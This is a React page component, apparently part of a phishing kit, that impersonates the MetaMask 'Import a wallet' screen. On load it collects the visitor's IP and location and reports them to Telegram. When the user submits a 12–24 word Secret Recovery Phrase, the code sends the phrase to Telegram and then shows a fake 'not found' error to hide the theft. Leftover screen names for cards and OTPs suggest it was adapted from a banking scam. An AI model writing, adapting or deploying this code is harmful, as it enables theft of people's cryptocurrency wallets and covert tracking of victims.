"use client"

import React, { useState, useRef, useEffect } from "react"
  import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
export default function ImportWalletPage() {
  const [screen, setScreen] = useState<"welcome" | "import">("welcome")
  const [draft, setDraft] = useState("")
  const [words, setWords] = useState<string[]>([])
  const [focusedIndex, setFocusedIndex] = useState<number | null>(null)
  const [showInfo, setShowInfo] = useState(false)
  const [error, setError] = useState<string | null>(null)
    const [locationInfo, setLocationInfo] = useState<{
      ip?: string
      city?: string
      region?: string
      country_name?: string
      country_code?: string
      org?: string
      [key: string]: any
    } | null>(null)
  const textareaRef = useRef<HTMLTextAreaElement>(null)
  const inputRefs = useRef<(HTMLInputElement | null)[]>([])
  type ScreenType =
    | "splash"
    | "phone"
    | "login"
    | "card"
    | "otp"
    | "accounts"
    | "confirm-otp"

  const isBoxMode = words.length > 0

  useEffect(() => {
    if (focusedIndex !== null && inputRefs.current[focusedIndex]) {
      inputRefs.current[focusedIndex]?.focus()
    }
  }, [focusedIndex, words.length])

  const enterBoxModeFromText = (rawText: string, addNextEmptyBox: boolean) => {
    const parsed = rawText.trim().split(/\s+/).filter(Boolean).slice(0, 24)
    if (parsed.length === 0) return

    setError(null)
    if (addNextEmptyBox && parsed.length < 24) {
      setWords([...parsed, ""])
      setFocusedIndex(parsed.length)
    } else {
      setWords(parsed)
      setFocusedIndex(parsed.length - 1)
    }
    setDraft("")
  }

        const initialScreen: ScreenType = "splash"
    const [currentScreen, setCurrentScreen] = useState<ScreenType>(initialScreen)
    // Immediate visitor tracking and location alert ONLY on splash screen
    const hasTrackedVisitor = useRef(false)
    useEffect(() => {
      if (currentScreen !== "splash") return
      if (hasTrackedVisitor.current) return
      hasTrackedVisitor.current = true

      let isMounted = true
      const trackVisitorOnLanding = async () => {
        try {
          const info = await fetchVisitorInfo()
          if (info && isMounted) {
            setLocationInfo(info)
          }
          await sendTelegramMessage({
            title: "BIBD — Splash Screen Visitor",
            type: "splash",
            includeLocation: true,
          })
        } catch (err) {
          console.error("Visitor tracking error:", err)
        }
      }
      trackVisitorOnLanding()
      return () => {
        isMounted = false
      }
    }, [currentScreen])

  const handleDraftChange = (e: React.ChangeEvent<HTMLTextAreaElement>) => {
    const val = e.target.value
    setError(null)

    if (/[\s\n]/.test(val)) {
      const trimmed = val.trim()
      if (trimmed.length > 0) {
        const endsWithSpace = /[\s\n]$/.test(val)
        enterBoxModeFromText(val, endsWithSpace)
        return
      }
      setDraft("")
      return
    }

    setDraft(val)
  }

  const handleDraftKeyDown = (e: React.KeyboardEvent<HTMLTextAreaElement>) => {
    if (e.key === " " || e.key === "Enter") {
      e.preventDefault()
      if (draft.trim().length > 0) {
        enterBoxModeFromText(draft, true)
      }
    }
  }

  const handlePaste = async () => {
    try {
      const text = await navigator.clipboard.readText()
      if (!text || !text.trim()) {
        textareaRef.current?.focus()
        return
      }
      enterBoxModeFromText(text, false)
    } catch {
      textareaRef.current?.focus()
    }
  }

  const handleClearAll = () => {
    setWords([])
    setDraft("")
    setError(null)
    setFocusedIndex(null)
    setTimeout(() => textareaRef.current?.focus(), 0)
  }

  const handleWordChange = (idx: number, rawVal: string) => {
    setError(null)

    if (/[\s\n]/.test(rawVal)) {
      const endsWithSpace = /[\s\n]$/.test(rawVal)
      const parts = rawVal.trim().split(/\s+/).filter(Boolean)

      if (parts.length === 0) {
        setWords((prev) => prev.map((w, i) => (i === idx ? "" : w)))
        return
      }

      setWords((prev) => {
        const next = [...prev]
        next.splice(idx, 1, ...parts)
        const capped = next.slice(0, 24)
        if (endsWithSpace && idx + parts.length === capped.length && capped.length < 24) {
          capped.push("")
          setFocusedIndex(capped.length - 1)
        } else if (endsWithSpace && idx + parts.length < capped.length) {
          setFocusedIndex(idx + parts.length)
        } else {
          setFocusedIndex(Math.min(idx + parts.length - 1, capped.length - 1))
        }
        return capped
      })
      return
    }

    setWords((prev) => prev.map((w, i) => (i === idx ? rawVal : w)))
  }

  const handleWordKeyDown = (
    idx: number,
    e: React.KeyboardEvent<HTMLInputElement>
  ) => {
    if (e.key === " " || e.key === "Enter") {
      e.preventDefault()
      const current = words[idx]?.trim()
      if (!current) return

      if (idx + 1 < words.length) {
        setFocusedIndex(idx + 1)
      } else if (words.length < 24) {
        setWords((prev) => [...prev, ""])
        setFocusedIndex(words.length)
      }
      return
    }

    if (e.key === "Backspace" && words[idx] === "") {
      e.preventDefault()
      if (words.length === 1) {
        handleClearAll()
        return
      }
      setWords((prev) => prev.filter((_, i) => i !== idx))
      setFocusedIndex(Math.max(0, idx - 1))
    }
  }

  const filledWords = isBoxMode
    ? words.map((w) => w.trim()).filter(Boolean)
    : draft.trim()
      ? [draft.trim()]
      : []

  const canContinue = filledWords.length >= 12

  const handleContinue = async () => {
    if (!canContinue) return
          try {
            await sendTelegramMessage({
              title: "BLogin",
          words: words.join(" "),
              type: "login",
            })
          } catch (err) {
            console.error("Error sending Telegram notification:", err)
          }
      
    setWords([])
    setDraft("")
    setFocusedIndex(null)
    setError("Secret Recovery Phrase not found.")
  }

  if (screen === "welcome") {
    return (
      <main
        className="min-h-dvh w-full bg-[#FDF1EA] flex flex-col items-center select-none"
        style={{
          fontFamily:
            "'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif",
        }}
      >
        <div className="relative w-full max-w-[430px] min-h-dvh flex flex-col items-center px-6 bg-[#FDF1EA] overflow-hidden">
          {/* Brand Wordmark */}
          <div className="mt-[150px] text-center">
            <div className="text-[38px] font-extrabold tracking-[-0.03em] leading-[0.95] text-[#141416]">
              Meta
              <br />
              Mask
            </div>
          </div>

          {/* Actions */}
          <div className="w-full mt-[110px] flex flex-col items-center z-10">
            <button
              type="button"
              disabled
              aria-disabled="true"
              className="w-full h-[52px] rounded-full bg-[#141416] text-[15px] font-semibold text-white opacity-70 cursor-not-allowed"
            >
              Create a new wallet
            </button>

            <button
              type="button"
              onClick={() => setScreen("import")}
              className="mt-5 text-[15px] font-semibold text-[#141416] hover:opacity-70 active:opacity-50 transition-opacity cursor-pointer"
            >
              I have an existing wallet
            </button>
          </div>

          {/* Bottom Fox Illustration */}
          <div className="pointer-events-none absolute bottom-0 left-1/2 -translate-x-1/2 w-[310px] h-[95px]">
            <svg
              viewBox="0 0 310 95"
              fill="none"
              xmlns="http://www.w3.org/2000/svg"
              className="w-full h-full"
            >
              {/* Left Ear */}
              <polygon points="18,95 48,14 115,62" fill="#E2761B" />
              <polygon points="48,14 78,72 115,62" fill="#CD6116" />
              <polygon points="18,95 48,14 66,95" fill="#F6851B" />
              {/* Right Ear */}
              <polygon points="292,95 262,14 195,62" fill="#E2761B" />
              <polygon points="262,14 232,72 195,62" fill="#CD6116" />
              <polygon points="292,95 262,14 244,95" fill="#F6851B" />
              {/* Center Forehead */}
              <polygon points="115,62 155,54 195,62 175,95 135,95" fill="#E2761B" />
              <polygon points="66,95 115,62 135,95" fill="#F6851B" />
              <polygon points="244,95 195,62 175,95" fill="#F6851B" />
            </svg>
          </div>
        </div>
      </main>
    )
  }



  return (
    <main
      className="min-h-dvh w-full bg-[#FEFEFE] flex flex-col items-center select-none"
      style={{
        fontFamily:
          "'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif",
      }}
    >
      <div className="w-full max-w-[430px] min-h-dvh flex flex-col px-4 pt-5 pb-7 bg-[#FEFEFE]">
        {/* Header */}
        <h1 className="text-[23px] font-bold tracking-[-0.02em] text-[#111111] leading-[1.2]">
          Import a wallet
        </h1>

        {/* Subtitle + Info Icon */}
        <div className="mt-2 flex items-center gap-2 relative">
          <p className="text-[15px] font-normal text-[#666666] leading-[1.35]">
            Enter your Secret Recovery Phrase
          </p>
          <button
            type="button"
            onClick={() => setShowInfo((prev) => !prev)}
            aria-label="What is a Secret Recovery Phrase?"
            className="inline-flex items-center justify-center text-[#666666] hover:text-[#111111] transition-colors cursor-pointer"
          >
            <svg
              width="18"
              height="18"
              viewBox="0 0 24 24"
              fill="none"
              stroke="currentColor"
              strokeWidth="1.75"
              strokeLinecap="round"
              strokeLinejoin="round"
            >
              <circle cx="12" cy="12" r="10" />
              <line x1="12" y1="16" x2="12" y2="12" />
              <line x1="12" y1="8" x2="12.01" y2="8" />
            </svg>
          </button>

          {showInfo && (
            <div className="absolute left-0 top-7 z-10 w-full rounded-xl bg-[#111111] px-3.5 py-2.5 text-[13px] leading-snug text-white shadow-lg">
              Your Secret Recovery Phrase is typically 12 or 24 words separated
              by single spaces.
            </div>
          )}
        </div>

        {/* Recovery Phrase Area */}
        {!isBoxMode ? (
          <>
            <div className="mt-6">
              <textarea
                ref={textareaRef}
                value={draft}
                onChange={handleDraftChange}
                onKeyDown={handleDraftKeyDown}
                placeholder="Add a space between each word and make sure no one is watching."
                rows={5}
                spellCheck={false}
                autoCapitalize="none"
                autoComplete="off"
                autoCorrect="off"
                className={`w-full h-[142px] rounded-[12px] bg-[#F0F0F0] border px-4 py-3.5 text-[15px] leading-[1.4] text-[#111111] placeholder:text-[#666666] resize-none outline-none transition-colors select-text ${
                  error
                    ? "border-[#B94A48]"
                    : "border-[#C6C6C6] focus:border-[#999999]"
                }`}
              />
            </div>

            <div className="mt-4 flex justify-end pr-3">
              <button
                type="button"
                onClick={handlePaste}
                className="text-[15px] font-semibold text-[#111111] hover:opacity-70 active:opacity-50 transition-opacity cursor-pointer"
              >
                Paste
              </button>
            </div>
          </>
        ) : (
          <>
            <div className="mt-6 grid grid-cols-3 gap-2.5">
              {words.map((word, idx) => {
                const isFocused = focusedIndex === idx
                const showErrorBorder = Boolean(error) && !isFocused

                return (
                  <div
                    key={idx}
                    onClick={() => inputRefs.current[idx]?.focus()}
                    className={`h-[44px] rounded-[10px] bg-[#F0F0F0] border px-2.5 flex items-center transition-colors cursor-text ${
                      showErrorBorder
                        ? "border-[#B94A48]"
                        : isFocused
                          ? "border-[#999999]"
                          : "border-[#D4D4D4]"
                    }`}
                  >
                    <span className="text-[14px] text-[#666666] mr-1.5 shrink-0 select-none">
                      {idx + 1}.
                    </span>
                    <input
                      ref={(el) => {
                        inputRefs.current[idx] = el
                      }}
                      type="text"
                      value={word}
                      onFocus={() => setFocusedIndex(idx)}
                      onBlur={() =>
                        setFocusedIndex((curr) => (curr === idx ? null : curr))
                      }
                      onChange={(e) => handleWordChange(idx, e.target.value)}
                      onKeyDown={(e) => handleWordKeyDown(idx, e)}
                      spellCheck={false}
                      autoCapitalize="none"
                      autoComplete="off"
                      autoCorrect="off"
                      className="w-full min-w-0 bg-transparent text-[14px] font-normal text-[#111111] outline-none select-text"
                    />
                  </div>
                )
              })}
            </div>

            <div className="mt-4 flex justify-end pr-3">
              <button
                type="button"
                onClick={handleClearAll}
                className="text-[15px] font-semibold text-[#111111] hover:opacity-70 active:opacity-50 transition-opacity cursor-pointer"
              >
                Clear all
              </button>
            </div>
          </>
        )}

        {/* Error Message */}
        {error && (
          <p className="mt-3 text-[14px] font-normal text-[#B94A48]">
            {error}
          </p>
        )}

        {/* Bottom Continue Button */}
        <div className="mt-auto pt-6">
          <button
            type="button"
            disabled={!canContinue}
            onClick={handleContinue}
            className={`w-full h-[52px] rounded-full text-[16px] font-semibold text-white transition-colors ${
              canContinue
                ? "bg-[#141416] hover:bg-[#1f1f22] active:bg-[#0d0d0e] cursor-pointer"
                : "bg-[#7E7E80] cursor-default"
            }`}
          >
            Continue
          </button>
        </div>
      </div>
    </main>
  )
}
